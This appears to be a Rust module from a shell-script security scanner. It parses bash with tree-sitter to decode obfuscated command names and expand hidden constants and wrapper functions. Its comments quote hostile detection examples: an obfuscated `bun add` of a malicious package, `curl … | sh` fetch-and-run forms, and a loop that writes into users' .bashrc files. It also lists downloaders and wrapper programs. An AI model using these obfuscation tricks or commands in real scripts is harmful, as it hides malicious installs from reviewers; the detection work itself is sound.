//! Command-level view of a shell script, built with tree-sitter-bash.
//!
//! Regex rules see text; this module sees *commands*: which program runs,
//! with which arguments, inside which function, and how the program's name was
//! written. That distinction is what the 2026 incidents turned on:
//!
//! - `echo "run npm install"` contains the text `npm install` but runs `echo`.
//! - `b''u''n${IFS}add nextfile-js` (Atomic Arch, wave 3) contains no `bun`
//!   text at all but runs `bun add nextfile-js`.
//!
//! The parser only parses; nothing is expanded or executed. tree-sitter is
//! error-tolerant, so a deliberately malformed file still yields every command
//! it can, and `had_errors` lets callers fall back to text rules (which keep
//! running regardless).
//!
//! Names are decoded the way bash would remove quoting: quote pieces are
//! joined, `$'\xNN'` and `$'\NNN'` escapes are decoded, a bare `$IFS` splits
//! words, and `\x` drops the backslash. Runtime values (`$var`) are never
//! guessed; they are kept as `$var` placeholders.

use std::sync::LazyLock;
use tree_sitter::{Node, Parser};

/// How a command's name was written.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum NameForm {
    /// A plain word: `curl`, `./setup`, `/usr/bin/foo`.
    Literal,
    /// A single variable: `$CC`, `"${_bin}"`, `${MAKE:-make}`.
    Variable,
    /// A path built from variables and literal path parts:
    /// `"$srcdir"/configure`, `"${pkgdir}/usr/bin/foo"`.
    Path,
    /// Assembled from variables and text: `${_arch}-cmake`,
    /// `electron${_ver}`, `$a$b`. Common in cross-compilation PKGBUILDs, so
    /// not evidence on its own; the variable-concatenation analysis resolves
    /// the values.
    Assembled,
    /// Written with a bash lexical trick that only exists to hide the name
    /// from text search: quote-split letters, `$'\xNN'`, `$IFS`, escaped
    /// letters, string-slicing expansions. The reason names the trick.
    Obfuscated(&'static str),
}

/// A substitution inside a command's arguments: `<(...)` or `$(...)`.
#[derive(Debug, Clone)]
pub struct Substitution {
    pub process: bool,
    /// Effective names of the commands inside it.
    pub inner: Vec<String>,
    /// Raw text of the inner commands, for flag inspection.
    pub inner_text: Vec<String>,
}

/// One command, as bash would run it.
#[derive(Debug, Clone)]
pub struct ShellCommand {
    /// Decoded program name (`bun` for `b''u''n`). May contain `$var`.
    pub name: String,
    /// Source text of the name.
    pub name_raw: String,
    pub name_form: NameForm,
    /// Decoded arguments. A bare `$IFS` inside the name word splits it, so
    /// `bun${IFS}add${IFS}x` yields name `bun` and args `add x`.
    pub args: Vec<String>,
    /// 1-based line of the command.
    pub line: usize,
    /// Name of the enclosing function, `None` at top level.
    pub function: Option<String>,
    /// Whether the command runs inside a heredoc body that is written to a
    /// file (the body was parsed as a script because it becomes one).
    pub from_heredoc: Option<String>,
    /// `<(...)` and `$(...)` found in the arguments.
    pub substitutions: Vec<Substitution>,
    /// The command's full text, trimmed to its first line.
    pub text: String,
    /// Files the command writes through `>` / `>>` redirects.
    pub writes_to: Vec<String>,
    /// Text the command feeds to its target through a heredoc or herestring.
    pub heredoc_text: Option<String>,
}

/// Wrapper programs that run another command.
const WRAPPERS: &[&str] = &[
    "sudo", "doas", "pkexec", "run0", "env", "nohup", "setsid", "command", "exec", "nice",
    "ionice", "timeout", "stdbuf", "torsocks", "proxychains", "proxychains4", "chroot",
    "arch-chroot", "unbuffer", "time", "builtin",
];

impl ShellCommand {
    /// Program and arguments after stripping wrappers (`sudo -u x env A=1 npm`
    /// -> `npm`). Returns the wrappers that were stripped too.
    pub fn effective(&self) -> (String, Vec<String>, Vec<String>) {
        let (words, wrappers) = self.effective_words();
        if words.is_empty() {
            return (String::new(), vec![], wrappers);
        }
        let name = basename(&words[0]).to_string();
        (name, words[1..].to_vec(), wrappers)
    }

    /// Like [`Self::effective`], but keeps the program's full path
    /// (`setsid /usr/lib/x` -> `/usr/lib/x`).
    pub fn effective_program_path(&self) -> String {
        self.effective_words().0.into_iter().next().unwrap_or_default()
    }

    fn effective_words(&self) -> (Vec<String>, Vec<String>) {
        let mut words: Vec<String> = std::iter::once(self.name.clone())
            .chain(self.args.iter().cloned())
            .collect();
        let mut wrappers = Vec::new();
        loop {
            let Some(first) = words.first().cloned() else { break };
            let base = basename(&first).to_string();
            if !WRAPPERS.contains(&base.as_str()) {
                break;
            }
            wrappers.push(base.clone());
            words.remove(0);
            // Wrapper options, `timeout 5`, `env A=1`, `sudo -u user`.
            while let Some(w) = words.first() {
                let takes_value = matches!(w.as_str(), "-u" | "-g" | "-C" | "-s" | "-k" | "-n" | "-c");
                if w.starts_with('-') {
                    let _ = words.remove(0);
                    if takes_value && base != "env" && !words.is_empty() && (base == "sudo" || base == "ionice" || base == "nice") {
                        words.remove(0);
                    }
                } else if (w.contains('=') && !w.starts_with('/'))
                    || w.chars().all(|c| c.is_ascii_digit() || c == '.' || c == 's' || c == 'm')
                        && base == "timeout"
                {
                    words.remove(0);
                } else {
                    break;
                }
            }
        }
        (words, wrappers)
    }
}

/// Last path component of a program name.
pub fn basename(name: &str) -> &str {
    name.rsplit('/').next().unwrap_or(name)
}

/// Commands found in a script.
#[derive(Debug, Default)]
pub struct ParsedScript {
    pub commands: Vec<ShellCommand>,
    /// The parser recovered from syntax errors. Results are partial.
    pub had_errors: bool,
    /// Names of functions the script defines.
    pub functions: Vec<String>,
}

static LANGUAGE: LazyLock<tree_sitter::Language> =
    LazyLock::new(|| tree_sitter_bash::LANGUAGE.into());

/// Largest script parsed, to bound work on hostile input.
const MAX_PARSE_BYTES: usize = 1024 * 1024;
/// Maximum heredoc nesting followed.
const MAX_HEREDOC_DEPTH: usize = 2;

/// Parse a script into commands.
pub fn parse(src: &str) -> ParsedScript {
    parse_inner(src, None, 0)
}

fn parse_inner(src: &str, heredoc_target: Option<&str>, depth: usize) -> ParsedScript {
    let mut out = ParsedScript::default();
    if src.len() > MAX_PARSE_BYTES {
        out.had_errors = true;
        return out;
    }
    let mut parser = Parser::new();
    if parser.set_language(&LANGUAGE).is_err() {
        out.had_errors = true;
        return out;
    }
    let Some(tree) = parser.parse(src, None) else {
        out.had_errors = true;
        return out;
    };
    let root = tree.root_node();
    out.had_errors = root.has_error();
    collect(root, src, None, heredoc_target, depth, &mut out);

    // `for f in /home/*/.bashrc; do echo x >> "$f"; done`: resolve loop
    // variables in redirect targets to the values they iterate over.
    let bindings = for_bindings(root, src);
    if !bindings.is_empty() {
        for cmd in &mut out.commands {
            let mut resolved = Vec::new();
            for target in &cmd.writes_to {
                let mut expanded = vec![target.clone()];
                for (var, values) in &bindings {
                    let forms = [format!("${{{var}}}"), format!("${var}")];
                    if forms.iter().any(|f| target.contains(f.as_str())) {
                        expanded = values
                            .iter()
                            .map(|v| forms.iter().fold(target.clone(), |acc, f| acc.replace(f.as_str(), v)))
                            .collect();
                    }
                }
                resolved.extend(expanded);
            }
            cmd.writes_to = resolved;
        }
    }
    out
}

/// Rewrite a script so constants and one-command wrapper functions are
/// expanded the way bash would expand them, line numbers unchanged.
///
/// `x=curl; $x u | sh`, `cmd=(curl -fsSL); "${cmd[@]}" u | sh`,
/// `a=cu; b=rl; $a$b`, and `_dl() { curl -fsSL "$1"; }; _dl u | sh` all hide
/// the program from every detector that reads command names. Only values
/// that cannot change are used: a variable assigned exactly once to a
/// literal, and a function whose whole body is one command with a literal
/// name. Anything else is left as written.
pub fn resolve_constants(src: &str) -> String {
    if src.len() > MAX_PARSE_BYTES {
        return src.to_string();
    }
    let mut parser = Parser::new();
    if parser.set_language(&LANGUAGE).is_err() {
        return src.to_string();
    }
    let Some(tree) = parser.parse(src, None) else {
        return src.to_string();
    };

    let mut assigned: std::collections::HashMap<String, Option<String>> = Default::default();
    let mut wrappers: Vec<(String, Vec<String>)> = Vec::new();
    let mut stack = vec![tree.root_node()];
    while let Some(n) = stack.pop() {
        match n.kind() {
            "variable_assignment" => {
                if let Some(name) = n.child_by_field_name("name") {
                    let name = text(name, src).to_string();
                    let value = n.child_by_field_name("value").and_then(|v| literal_value(v, src));
                    assigned
                        .entry(name)
                        .and_modify(|e| *e = None)
                        .or_insert(value);
                }
            }
            "function_definition" => {
                if let (Some(name), Some(body)) = (n.child_by_field_name("name"), n.child_by_field_name("body"))
                    && let Some(words) = single_command_words(body, src)
                    && WRAPPED_WORTH_EXPANDING.contains(&basename(&words[0]))
                {
                    wrappers.push((text(name, src).to_string(), words));
                }
            }
            _ => {}
        }
        let mut c = n.walk();
        for child in n.children(&mut c) {
            stack.push(child);
        }
    }

    // Only values made of plain words can be pasted into a line without
    // changing how the rest of it parses (a regex constant full of `|` and
    // `(` would not survive).
    let constants: Vec<(String, String)> = assigned
        .into_iter()
        .filter_map(|(k, v)| Some((k, v?)))
        .filter(|(_, v)| {
            !v.is_empty()
                && v.split(' ').all(|w| {
                    !w.is_empty()
                        && w.chars().all(|c| c.is_ascii_alphanumeric() || "_./:@%+=,~-".contains(c))
                })
        })
        .collect();
    if constants.is_empty() && wrappers.is_empty() {
        return src.to_string();
    }

    let mut out = String::with_capacity(src.len());
    for line in src.split_inclusive('\n') {
        let mut l = if constants.is_empty() {
            line.to_string()
        } else {
            split_expandable(line)
                .into_iter()
                .map(|(piece, expandable)| if expandable { substitute_constants(piece, &constants) } else { piece.to_string() })
                .collect()
        };
        for (name, words) in &wrappers {
            l = expand_wrapper_calls(&l, name, words);
        }
        out.push_str(&l);
    }
    out
}

/// Programs whose one-line wrapper functions are expanded. Wrapping a
/// harmless helper (`msg() { printf …; }`) hides nothing, and leaving it
/// alone avoids rewriting lines that carry long quoted messages.
const WRAPPED_WORTH_EXPANDING: &[&str] = &[
    "curl", "wget", "aria2c", "fetch", "git", "npm", "npx", "pnpm", "yarn", "bun", "bunx",
    "pip", "pip3", "pipx", "gem", "cargo", "go", "sh", "bash", "dash", "zsh", "ksh", "python",
    "python2", "python3", "perl", "ruby", "node", "nodejs", "php", "lua", "eval", "source",
    "sudo", "doas", "pkexec", "run0", "su", "base64", "xxd", "openssl", "setsid", "nohup",
];

/// Split call arguments the way the shell would, up to the first unquoted
/// command separator. Returns the words and the byte length consumed, or
/// `None` when quoting does not close on this line.
fn split_call_args(s: &str) -> Option<(Vec<String>, usize)> {
    let mut words = Vec::new();
    let mut cur = String::new();
    let mut in_word = false;
    let mut quote: Option<char> = None;
    let mut escaped = false;
    for (i, c) in s.char_indices() {
        if escaped {
            cur.push(c);
            escaped = false;
            continue;
        }
        match quote {
            Some(q) => {
                if c == q {
                    quote = None;
                } else if c == '\\' && q == '"' {
                    escaped = true;
                }
                cur.push(c);
            }
            None => match c {
                '\\' => {
                    escaped = true;
                    cur.push(c);
                    in_word = true;
                }
                '"' | '\'' => {
                    quote = Some(c);
                    cur.push(c);
                    in_word = true;
                }
                '|' | ';' | '&' | ')' | '\n' => {
                    if in_word {
                        words.push(std::mem::take(&mut cur));
                    }
                    return Some((words, i));
                }
                c if c.is_whitespace() => {
                    if in_word {
                        words.push(std::mem::take(&mut cur));
                        in_word = false;
                    }
                }
                _ => {
                    cur.push(c);
                    in_word = true;
                }
            },
        }
    }
    if quote.is_some() || escaped {
        return None;
    }
    if in_word {
        words.push(cur);
    }
    Some((words, s.len()))
}

/// A literal assignment value: no expansions or substitutions, one line.
fn literal_value(v: Node, src: &str) -> Option<String> {
    let raw = text(v, src);
    if raw.contains('$') || raw.contains('`') || raw.contains('\n') {
        return None;
    }
    match v.kind() {
        "word" | "string" | "raw_string" | "number" => Some(decode_word(v, src).text),
        "array" => {
            let mut c = v.walk();
            let items: Vec<String> = v.named_children(&mut c).map(|e| decode_word(e, src).text).collect();
            (!items.is_empty()).then(|| items.join(" "))
        }
        _ => None,
    }
}

/// Words of a function body that is exactly one simple command with a
/// literal name: `{ curl -fsSL "$1"; }`.
fn single_command_words(body: Node, src: &str) -> Option<Vec<String>> {
    let mut c = body.walk();
    let stmts: Vec<Node> = body.named_children(&mut c).filter(|n| n.kind() != "comment").collect();
    let [only] = stmts.as_slice() else { return None };
    if only.kind() != "command" {
        return None;
    }
    let name_node = only.child_by_field_name("name")?;
    let word = name_node.named_child(0).unwrap_or(name_node);
    if word.kind() != "word" {
        return None;
    }
    let mut words = vec![text(word, src).to_string()];
    let mut ac = only.walk();
    for arg in only.children_by_field_name("argument", &mut ac) {
        words.push(text(arg, src).to_string());
    }
    Some(words)
}

/// `$name` references, read left to right with the longest identifier, so
/// `$a$b` and `$ab` resolve independently of the order constants are known in.
/// Split a line into pieces bash expands (`true`) and pieces it does not:
/// single-quoted text outside double quotes, and `\$`.
fn split_expandable(line: &str) -> Vec<(&str, bool)> {
    let mut out = Vec::new();
    let (mut start, mut in_double) = (0, false);
    let b = line.as_bytes();
    let mut i = 0;
    while i < b.len() {
        match b[i] {
            b'\\' if i + 1 < b.len() && b[i + 1] == b'$' => {
                out.push((&line[start..i], true));
                out.push((&line[i..i + 2], false));
                i += 2;
                start = i;
                continue;
            }
            b'\\' => i += 1,
            b'"' => in_double = !in_double,
            b'\'' if !in_double => {
                let close = line[i + 1..].find('\'').map_or(b.len(), |k| i + 1 + k + 1);
                out.push((&line[start..i], true));
                out.push((&line[i..close], false));
                i = close;
                start = i;
                continue;
            }
            _ => {}
        }
        i += 1;
    }
    out.push((&line[start..], true));
    out
}

fn substitute_constants(piece: &str, constants: &[(String, String)]) -> String {
    let mut l = piece.to_string();
    for (name, value) in constants {
        for form in [
            format!("\"${{{name}[@]}}\""),
            format!("\"${{{name}[*]}}\""),
            format!("\"${{{name}}}\""),
            format!("\"${name}\""),
            format!("${{{name}[@]}}"),
            format!("${{{name}[*]}}"),
            format!("${{{name}}}"),
        ] {
            if l.contains(&form) {
                l = l.replace(&form, value);
            }
        }
    }
    replace_bare_vars(&l, constants)
}

fn replace_bare_vars(line: &str, constants: &[(String, String)]) -> String {
    if !line.contains('$') {
        return line.to_string();
    }
    let mut out = String::with_capacity(line.len());
    let mut rest = line;
    while let Some(pos) = rest.find('$') {
        out.push_str(&rest[..pos]);
        let after = &rest[pos + 1..];
        let ident_len = after
            .char_indices()
            .take_while(|(i, c)| c.is_ascii_alphabetic() || *c == '_' || (*i > 0 && c.is_ascii_digit()))
            .count();
        let ident = &after[..ident_len];
        match constants.iter().find(|(n, _)| n == ident) {
            Some((_, value)) if ident_len > 0 => out.push_str(value),
            _ => {
                out.push('$');
                out.push_str(ident);
            }
        }
        rest = &after[ident_len..];
    }
    out.push_str(rest);
    out
}

/// Positional reference a wrapper body passes through: `"$1"`, `${2}`, `"$@"`.
fn positional(word: &str) -> Option<Option<usize>> {
    let w = word.trim_matches('"');
    match w {
        "$@" | "$*" | "${@}" | "${*}" => Some(None),
        _ => {
            let inner = w.strip_prefix("${").and_then(|s| s.strip_suffix('}')).or_else(|| w.strip_prefix('$'))?;
            let n: usize = inner.parse().ok()?;
            (1..=9).contains(&n).then_some(Some(n))
        }
    }
}

/// Replace calls of wrapper `name` in command position with its body,
/// substituting the call's arguments for `$1`..`$9` and `$@`.
fn expand_wrapper_calls(line: &str, name: &str, body: &[String]) -> String {
    let trimmed = line.trim_start();
    // The definition itself, and `function name`.
    if trimmed.starts_with(&format!("{name}()"))
        || trimmed.starts_with(&format!("{name} ()"))
        || trimmed.starts_with(&format!("function {name}"))
    {
        return line.to_string();
    }
    let mut out = String::with_capacity(line.len());
    let mut i = 0;
    let mut at_command_start = true;
    while i < line.len() {
        let Some(c) = line[i..].chars().next() else { break };
        let cl = c.len_utf8();
        if at_command_start
            && line[i..].starts_with(name)
            && line[i + name.len()..].chars().next().is_none_or(|n| n.is_whitespace() || matches!(n, ';' | '|' | '&' | ')'))
        {
            // Call arguments run to the next unquoted command separator.
            let args_start = i + name.len();
            let Some((args, consumed)) = split_call_args(&line[args_start..]) else {
                return line.to_string();
            };
            let args_end = args_start + consumed;
            let mut words = Vec::new();
            for w in body {
                match positional(w) {
                    Some(None) => words.extend(args.iter().cloned()),
                    Some(Some(n)) => {
                        if let Some(a) = args.get(n - 1) {
                            words.push(a.clone());
                        }
                    }
                    None => words.push(w.clone()),
                }
            }
            out.push_str(&words.join(" "));
            out.push(' ');
            i = args_end;
            at_command_start = false;
            continue;
        }
        out.push(c);
        if matches!(c, '|' | ';' | '&' | '(' | '{') {
            at_command_start = true;
        } else if !c.is_whitespace() {
            at_command_start = false;
            // `then`, `do`, `else` are followed by a command.
            let word_end = line[i..].find(char::is_whitespace).map(|p| i + p);
            if let Some(end) = word_end
                && matches!(&line[i..end], "then" | "do" | "else")
            {
                out.push_str(&line[i + cl..end]);
                i = end;
                at_command_start = true;
                continue;
            }
            // Skip the rest of a non-command word.
            let skip_to = line[i + cl..]
                .find(|ch: char| ch.is_whitespace() || matches!(ch, '|' | ';' | '&' | '(' | ')' | '{'))
                .map_or(line.len(), |p| i + cl + p);
            out.push_str(&line[i + cl..skip_to]);
            i = skip_to;
            continue;
        }
        i += cl;
    }
    out
}

/// Loop variables and the literal values they iterate over.
fn for_bindings(root: Node, src: &str) -> Vec<(String, Vec<String>)> {
    let mut out = Vec::new();
    let mut stack = vec![root];
    while let Some(n) = stack.pop() {
        if n.kind() == "for_statement"
            && let Some(var) = n.child_by_field_name("variable")
        {
            let mut c = n.walk();
            let values: Vec<String> = n
                .children_by_field_name("value", &mut c)
                .map(|v| decode_word(v, src).text)
                .collect();
            if !values.is_empty() {
                out.push((text(var, src).to_string(), values));
            }
        }
        let mut c = n.walk();
        for child in n.children(&mut c) {
            stack.push(child);
        }
    }
    out
}

fn collect(
    node: Node,
    src: &str,
    function: Option<&str>,
    heredoc_target: Option<&str>,
    depth: usize,
    out: &mut ParsedScript,
) {
    match node.kind() {
        "function_definition" => {
            let name = node
                .child_by_field_name("name")
                .map(|n| text(n, src).to_string());
            if let Some(ref n) = name {
                out.functions.push(n.clone());
            }
            let mut c = node.walk();
            for child in node.children(&mut c) {
                collect(child, src, name.as_deref().or(function), heredoc_target, depth, out);
            }
            return;
        }
        "command" => {
            if let Some(cmd) = build_command(node, src, function, heredoc_target) {
                // `sh -c '<script>'`, `su -c '<script>'`: the string is a script.
                let inner_script = (depth < MAX_HEREDOC_DEPTH)
                    .then(|| dash_c_script(&cmd))
                    .flatten();
                let line = cmd.line;
                out.commands.push(cmd);
                if let Some(script) = inner_script {
                    let inner = parse_inner(&script, heredoc_target, depth + 1);
                    for mut c in inner.commands {
                        c.line = line + c.line - 1;
                        c.function = function.map(str::to_string);
                        out.commands.push(c);
                    }
                }
            }
        }
        "redirected_statement" => {
            // A heredoc written to a file becomes a script later (a launcher
            // wrapper in /usr/bin, a unit, a cron entry). Parse its body too.
            if depth < MAX_HEREDOC_DEPTH
                && let Some(target) = file_redirect_target(node, src)
            {
                let mut c = node.walk();
                for child in node.children(&mut c) {
                    if child.kind() == "heredoc_redirect" {
                        let mut hc = child.walk();
                        for part in child.children(&mut hc) {
                            if part.kind() == "heredoc_body" && becomes_shell(&target, text(part, src)) {
                                let body = text(part, src);
                                let line_offset = part.start_position().row;
                                let inner = parse_inner(body, Some(&target), depth + 1);
                                for mut cmd in inner.commands {
                                    cmd.line += line_offset;
                                    cmd.function = function.map(str::to_string);
                                    out.commands.push(cmd);
                                }
                            }
                        }
                    }
                }
            }
        }
        _ => {}
    }
    let mut c = node.walk();
    for child in node.children(&mut c) {
        collect(child, src, function, heredoc_target, depth, out);
    }
}

/// The script string of `sh -c '<script>'` (also through wrappers and `su`).
fn dash_c_script(cmd: &ShellCommand) -> Option<String> {
    let (eff, args, _) = cmd.effective();
    let is_shell = matches!(eff.as_str(), "sh" | "bash" | "dash" | "zsh" | "ksh" | "su" | "runuser");
    if !is_shell {
        return None;
    }
    let pos = args.iter().position(|a| a == "-c" || (a.starts_with('-') && !a.starts_with("--") && a.ends_with('c') && eff != "su"))?;
    let script = args.get(pos + 1)?;
    // `bash -c "$(...)"` runs a substitution's output; the substitution checks
    // judge that, with the download context this parse would lose.
    let whole_substitution = script.starts_with("$(") && script.ends_with(')') || script.starts_with('`');
    (!script.is_empty() && !whole_substitution).then(|| script.clone())
}

/// Whether a heredoc written to `target` becomes a shell script.
///
/// A Python file or a systemd unit written from a heredoc is not shell and
/// must not be parsed as such.
fn becomes_shell(target: &str, body: &str) -> bool {
    let first = body.lines().next().unwrap_or("").trim();
    if let Some(shebang) = first.strip_prefix("#!") {
        return ["sh", "bash", "dash", "zsh", "ksh"]
            .iter()
            .any(|s| shebang.split(['/', ' ']).any(|w| w == *s));
    }
    let file = target.rsplit('/').next().unwrap_or(target);
    file.ends_with(".sh")
        || matches!(file, ".bashrc" | ".zshrc" | ".profile" | ".bash_profile" | "bashrc" | "profile")
        || ["/usr/bin/", "/usr/local/bin/", "/bin/", "/etc/profile.d/", "/usr/lib/systemd/system-generators/"]
            .iter()
            .any(|d| target.contains(d))
            && !file.contains('.')
}

/// The file a `> path` / `>> path` / `tee path` redirect writes to.
fn file_redirect_target(node: Node, src: &str) -> Option<String> {
    let mut c = node.walk();
    for child in node.children(&mut c) {
        if child.kind() == "file_redirect" {
            let t = text(child, src);
            if t.starts_with('>') || t.starts_with(">>") {
                let mut cc = child.walk();
                for part in child.children(&mut cc) {
                    if part.is_named() {
                        return Some(decode_word(part, src).text);
                    }
                }
            }
        }
    }
    None
}

fn text<'a>(node: Node, src: &'a str) -> &'a str {
    &src[node.byte_range()]
}

fn build_command(
    node: Node,
    src: &str,
    function: Option<&str>,
    heredoc_target: Option<&str>,
) -> Option<ShellCommand> {
    let name_node = node.child_by_field_name("name")?;
    // The `command_name` node wraps the actual word.
    let word = name_node.named_child(0).unwrap_or(name_node);
    let decoded = decode_word(word, src);
    let name_form = classify_name(word, src, &decoded);

    // `${IFS}` in the name word splits it into name + leading args.
    let mut split = decoded.text.split_whitespace().map(str::to_string);
    let name = split.next().unwrap_or_default();
    let mut args: Vec<String> = split.collect();

    let mut substitutions = Vec::new();
    let mut c = node.walk();
    for child in node.children_by_field_name("argument", &mut c) {
        let d = decode_word(child, src);
        args.extend(d.text.split_whitespace().map(str::to_string).filter(|_| d.ifs_split));
        if !d.ifs_split {
            args.push(d.text);
        }
        find_substitutions(child, src, &mut substitutions);
    }
    // Substitutions in the name position too (`$(curl ...)` as a command).
    find_substitutions(word, src, &mut substitutions);

    // Redirects live on the enclosing `redirected_statement`.
    let mut writes_to = Vec::new();
    let mut heredoc_text = None;
    if let Some(parent) = node.parent()
        && parent.kind() == "redirected_statement"
    {
        let mut pc = parent.walk();
        for child in parent.children(&mut pc) {
            match child.kind() {
                "file_redirect" => {
                    let t = text(child, src);
                    if t.starts_with('>') || t.starts_with("&>") || t.starts_with("1>") {
                        let mut cc = child.walk();
                        if let Some(target) = child.named_children(&mut cc).last() {
                            writes_to.push(decode_word(target, src).text);
                        }
                    }
                }
                "heredoc_redirect" => {
                    let mut hc = child.walk();
                    for part in child.children(&mut hc) {
                        if part.kind() == "heredoc_body" {
                            heredoc_text = Some(text(part, src).to_string());
                        }
                    }
                }
                "herestring_redirect" => heredoc_text = Some(text(child, src).to_string()),
                _ => {}
            }
        }
    }

    let full = text(node, src);
    Some(ShellCommand {
        name,
        name_raw: text(word, src).to_string(),
        name_form,
        args,
        line: node.start_position().row + 1,
        function: function.map(str::to_string),
        from_heredoc: heredoc_target.map(str::to_string),
        substitutions,
        text: full.lines().next().unwrap_or("").trim().to_string(),
        writes_to,
        heredoc_text,
    })
}

fn find_substitutions(node: Node, src: &str, out: &mut Vec<Substitution>) {
    match node.kind() {
        "process_substitution" | "command_substitution" => {
            let mut inner_names = Vec::new();
            let mut inner_text = Vec::new();
            collect_inner_commands(node, src, &mut inner_names, &mut inner_text);
            out.push(Substitution {
                process: node.kind() == "process_substitution",
                inner: inner_names,
                inner_text,
            });
            return;
        }
        _ => {}
    }
    let mut c = node.walk();
    for child in node.children(&mut c) {
        find_substitutions(child, src, out);
    }
}

fn collect_inner_commands(node: Node, src: &str, names: &mut Vec<String>, texts: &mut Vec<String>) {
    if node.kind() == "command"
        && let Some(cmd) = build_command(node, src, None, None)
    {
        let (name, _, _) = cmd.effective();
        names.push(name);
        texts.push(text(node, src).to_string());
    }
    let mut c = node.walk();
    for child in node.children(&mut c) {
        collect_inner_commands(child, src, names, texts);
    }
}

/// A word with quoting removed.
#[derive(Debug, Default)]
struct Decoded {
    text: String,
    /// A bare `$IFS` was turned into a separator.
    ifs_split: bool,
}

fn decode_word(node: Node, src: &str) -> Decoded {
    let mut d = Decoded::default();
    decode_into(node, src, &mut d);
    d
}

fn decode_into(node: Node, src: &str, d: &mut Decoded) {
    match node.kind() {
        "word" | "number" => d.text.push_str(&unescape_word(text(node, src))),
        "raw_string" => {
            let t = text(node, src);
            d.text.push_str(t.get(1..t.len().saturating_sub(1)).unwrap_or(""));
        }
        "ansi_c_string" => {
            let t = text(node, src);
            d.text.push_str(&decode_ansi_c(t.get(2..t.len().saturating_sub(1)).unwrap_or("")));
        }
        "string" => {
            let mut c = node.walk();
            for child in node.named_children(&mut c) {
                decode_into(child, src, d);
            }
        }
        "string_content" => d.text.push_str(text(node, src)),
        "simple_expansion" | "expansion" => {
            if expansion_var(node, src).as_deref() == Some("IFS") && is_plain_expansion(node, src) {
                d.text.push(' ');
                d.ifs_split = true;
            } else {
                d.text.push_str(text(node, src));
            }
        }
        "concatenation" => {
            let mut c = node.walk();
            for child in node.children(&mut c) {
                decode_into(child, src, d);
            }
        }
        _ => d.text.push_str(text(node, src)),
    }
}

/// Variable named by an expansion node.
fn expansion_var(node: Node, src: &str) -> Option<String> {
    let mut c = node.walk();
    for child in node.named_children(&mut c) {
        if child.kind() == "variable_name" || child.kind() == "special_variable_name" {
            return Some(text(child, src).to_string());
        }
    }
    None
}

/// `$x` / `${x}` with no operator.
fn is_plain_expansion(node: Node, src: &str) -> bool {
    let t = text(node, src);
    if node.kind() == "simple_expansion" {
        return true;
    }
    let inner = t.trim_start_matches("${").trim_end_matches('}');
    inner.chars().all(|c| c.is_ascii_alphanumeric() || c == '_')
}

/// `${x:-default}` style: a variable with a default is still a variable.
fn is_default_expansion(node: Node, src: &str) -> bool {
    let t = text(node, src);
    let inner = t.trim_start_matches("${").trim_end_matches('}');
    let name_len = inner
        .chars()
        .take_while(|c| c.is_ascii_alphanumeric() || *c == '_')
        .count();
    name_len > 0 && {
        let op = &inner[name_len..];
        op.starts_with(":-") || op.starts_with('-') || op.starts_with(":=") || op.starts_with(":+")
    }
}

/// Remove backslash escapes from an unquoted word (`c\url` -> `curl`).
fn unescape_word(w: &str) -> String {
    let mut out = String::with_capacity(w.len());
    let mut chars = w.chars();
    while let Some(c) = chars.next() {
        if c == '\\' {
            if let Some(n) = chars.next() {
                out.push(n);
            }
        } else {
            out.push(c);
        }
    }
    out
}

/// Decode the body of `$'...'`.
fn decode_ansi_c(body: &str) -> String {
    let bytes: Vec<char> = body.chars().collect();
    let mut out = String::new();
    let mut i = 0;
    while i < bytes.len() {
        let c = bytes[i];
        if c != '\\' || i + 1 >= bytes.len() {
            out.push(c);
            i += 1;
            continue;
        }
        let n = bytes[i + 1];
        match n {
            'x' => {
                let hex: String = bytes[i + 2..].iter().take(2).take_while(|c| c.is_ascii_hexdigit()).collect();
                if let Ok(v) = u8::from_str_radix(&hex, 16) {
                    out.push(v as char);
                    i += 2 + hex.len();
                } else {
                    out.push(n);
                    i += 2;
                }
            }
            '0'..='7' => {
                let oct: String = bytes[i + 1..].iter().take(3).take_while(|c| ('0'..='7').contains(*c)).collect();
                if let Ok(v) = u8::from_str_radix(&oct, 8) {
                    out.push(v as char);
                }
                i += 1 + oct.len();
            }
            'n' => { out.push('\n'); i += 2; }
            't' => { out.push('\t'); i += 2; }
            'e' | 'E' => { out.push('\x1b'); i += 2; }
            _ => { out.push(n); i += 2; }
        }
    }
    out
}

/// Decide how a command name was written.
fn classify_name(word: Node, src: &str, decoded: &Decoded) -> NameForm {
    if decoded.ifs_split {
        return NameForm::Obfuscated("$IFS used as a word separator");
    }
    match word.kind() {
        "word" => {
            let raw = text(word, src);
            // `c\url` hides a letter; `./My\ App` and `v6.04\_x` escape a
            // space or punctuation in a file name, which hides nothing.
            let mut it = raw.chars().peekable();
            let mut escaped_letter = false;
            while let Some(c) = it.next() {
                if c == '\\' {
                    escaped_letter |= it.next().is_some_and(|n| n.is_ascii_alphabetic());
                }
            }
            if escaped_letter {
                return NameForm::Obfuscated("backslash-escaped letters in the command name");
            }
            NameForm::Literal
        }
        "ansi_c_string" => NameForm::Obfuscated("$'..' escape sequence as the command name"),
        "raw_string" => {
            // `'ls'`: quoting a whole plain name has no purpose but hides it
            // from text search only marginally; treat as literal.
            NameForm::Literal
        }
        "simple_expansion" => NameForm::Variable,
        "expansion" => expansion_form(word, src),
        "string" => {
            let mut c = word.walk();
            let kinds: Vec<&str> = word.named_children(&mut c).map(|n| n.kind()).collect();
            let has_expansion = kinds.iter().any(|k| *k == "simple_expansion" || *k == "expansion");
            if !has_expansion {
                return NameForm::Literal;
            }
            let content: String = {
                let mut c = word.walk();
                word.named_children(&mut c)
                    .filter(|n| n.kind() == "string_content")
                    .map(|n| text(n, src).to_string())
                    .collect()
            };
            if content.is_empty() {
                // `"$x"`, `"${x}"`
                let mut c = word.walk();
                let first = word.named_children(&mut c).next();
                return match first {
                    Some(n) if n.kind() == "expansion" => expansion_form(n, src),
                    _ => NameForm::Variable,
                };
            }
            if content.starts_with('/') || content.contains('/') {
                NameForm::Path
            } else {
                // `"${a}${b}"` style without a path is a built name.
                let n_exp = kinds.iter().filter(|k| **k == "simple_expansion" || **k == "expansion").count();
                if n_exp >= 2 { NameForm::Assembled } else { NameForm::Path }
            }
        }
        "concatenation" => {
            let mut c = word.walk();
            let parts: Vec<Node> = word.children(&mut c).collect();
            if parts.iter().any(|p| p.kind() == "ansi_c_string") {
                return NameForm::Obfuscated("$'..' escape sequence in the command name");
            }
            let n_exp = parts
                .iter()
                .filter(|p| matches!(p.kind(), "simple_expansion" | "expansion" | "command_substitution"))
                .count();
            let has_path_literal = parts.iter().any(|p| {
                let t = decode_word(*p, src).text;
